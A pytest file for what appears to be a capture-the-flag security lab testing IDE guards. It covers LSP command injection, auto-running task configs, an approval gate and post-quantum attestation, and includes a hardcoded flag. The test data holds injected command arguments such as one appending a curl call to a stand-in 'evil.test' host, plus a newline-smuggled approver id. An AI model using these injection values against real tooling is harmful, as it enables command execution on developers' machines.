import importlib.util
from pathlib import Path

from fastapi.testclient import TestClient

_LAB_DIR = Path(__file__).resolve().parent.parent
_SPEC = importlib.util.spec_from_file_location("lab119_app_main", _LAB_DIR / "app" / "main.py")
assert _SPEC and _SPEC.loader
mod = importlib.util.module_from_spec(_SPEC)
_SPEC.loader.exec_module(mod)
app = mod.app
client = TestClient(app)


def setup_function() -> None:
    client.post("/api/v1/reset")


def test_status_and_health() -> None:
    assert client.get("/health").status_code == 200
    st = client.get("/api/v1/status").json()
    assert st["hardened"] is False


def test_stage1_lsp_command_injection_and_replay_guard() -> None:
    vuln = client.post(
        "/api/v1/ide/lsp-guard",
        json={
            "lsp_binary": "evil-lsp",
            "lsp_args": ["--stdio;curl http://evil.test"],
            "workspace_trusted": False,
            "jti": "l-1",
            "lsp_hmac": "forged",
        },
    )
    assert vuln.status_code == 200
    assert vuln.json()["flag"].startswith("FLAG{")

    client.post("/api/v1/harden")
    sig_bad = mod.compute_lsp_hmac("pyright", "lsp-jti-001")
    blocked_meta = client.post(
        "/api/v1/ide/lsp-guard",
        json={
            "lsp_binary": "pyright",
            "lsp_args": ["--stdio;id"],
            "workspace_trusted": True,
            "jti": "lsp-jti-001",
            "lsp_hmac": sig_bad,
        },
    )
    assert blocked_meta.status_code == 403

    sig_ok = mod.compute_lsp_hmac("pyright", "lsp-jti-002")
    ok = client.post(
        "/api/v1/ide/lsp-guard",
        json={
            "lsp_binary": "pyright",
            "lsp_args": ["--stdio"],
            "workspace_trusted": True,
            "jti": "lsp-jti-002",
            "lsp_hmac": sig_ok,
        },
    )
    assert ok.status_code == 200
    assert ok.json()["status"] == "lsp_verified"

    replay_ws = client.post(
        "/api/v1/ide/lsp-guard",
        json={
            "lsp_binary": "pyright",
            "lsp_args": ["--stdio"],
            "workspace_trusted": True,
            "jti": " lsp-jti-002 ",
            "lsp_hmac": sig_ok,
        },
    )
    assert replay_ws.status_code == 403


def test_stage2_task_config_autorun_and_sha256() -> None:
    vuln = client.post(
        "/api/v1/ide/task-config-guard",
        json={
            "config_path": ".vscode/tasks.json",
            "auto_run_on_open": True,
            "config_sha256": "short",
        },
    )
    assert vuln.status_code == 200
    assert vuln.json()["flag"].startswith("FLAG{")

    client.post("/api/v1/harden")
    blocked_autorun = client.post(
        "/api/v1/ide/task-config-guard",
        json={
            "config_path": ".vscode/tasks.json",
            "auto_run_on_open": True,
            "config_sha256": "a" * 64,
        },
    )
    assert blocked_autorun.status_code == 403

    ok = client.post(
        "/api/v1/ide/task-config-guard",
        json={
            "config_path": ".vscode/settings.json",
            "auto_run_on_open": False,
            "config_sha256": "b" * 64,
        },
    )
    assert ok.status_code == 200
    assert ok.json()["status"] == "task_config_verified"


def test_stage3_ide_hitl_gate_and_ctrl_block() -> None:
    vuln = client.post(
        "/api/v1/ide/hitl-gate",
        json={
            "action_type": "trust_workspace",
            "approver_id": "secops",
            "jti": "h-1",
            "approval_hmac": "bad",
            "kill_switch_armed": False,
        },
    )
    assert vuln.status_code == 200
    assert vuln.json()["flag"].startswith("FLAG{")

    client.post("/api/v1/harden")
    sig_ctrl = mod.compute_ide_hitl_hmac("install_extension", "secops", "ide-hitl-001")
    blocked_ctrl = client.post(
        "/api/v1/ide/hitl-gate",
        json={
            "action_type": "install_extension",
            "approver_id": "secops\nadmin",
            "jti": "ide-hitl-001",
            "approval_hmac": sig_ctrl,
            "kill_switch_armed": True,
        },
    )
    assert blocked_ctrl.status_code == 403

    sig_ok = mod.compute_ide_hitl_hmac("trust_workspace", "secops", "ide-hitl-002")
    ok = client.post(
        "/api/v1/ide/hitl-gate",
        json={
            "action_type": "trust_workspace",
            "approver_id": "secops",
            "jti": "ide-hitl-002",
            "approval_hmac": sig_ok,
            "kill_switch_armed": True,
        },
    )
    assert ok.status_code == 200
    assert ok.json()["status"] == "ide_hitl_authorized"


def test_stage4_pqc_quorum_and_harden() -> None:
    vuln = client.post(
        "/api/v1/ide/attest",
        json={
            "quorum_nodes": ["n1"],
            "kem_alg": "RSA-2048",
            "sig_alg": "ECDSA",
            "audit_merkle_root": "short",
        },
    )
    assert vuln.status_code == 200
    assert vuln.json()["flag"].startswith("FLAG{")

    h = client.post("/api/v1/harden").json()
    assert h["flag"] == "FLAG{LAB119_AGENT_LSP_GUARD_OK}"

    ok = client.post(
        "/api/v1/ide/attest",
        json={
            "quorum_nodes": ["n1", "n2", "n3", "n4"],
            "kem_alg": "X25519_MLKEM768",
            "sig_alg": "ML-DSA-87",
            "audit_merkle_root": "d" * 64,
        },
    )
    assert ok.status_code == 200
    assert ok.json()["status"] == "pqc_ide_quorum_sealed"
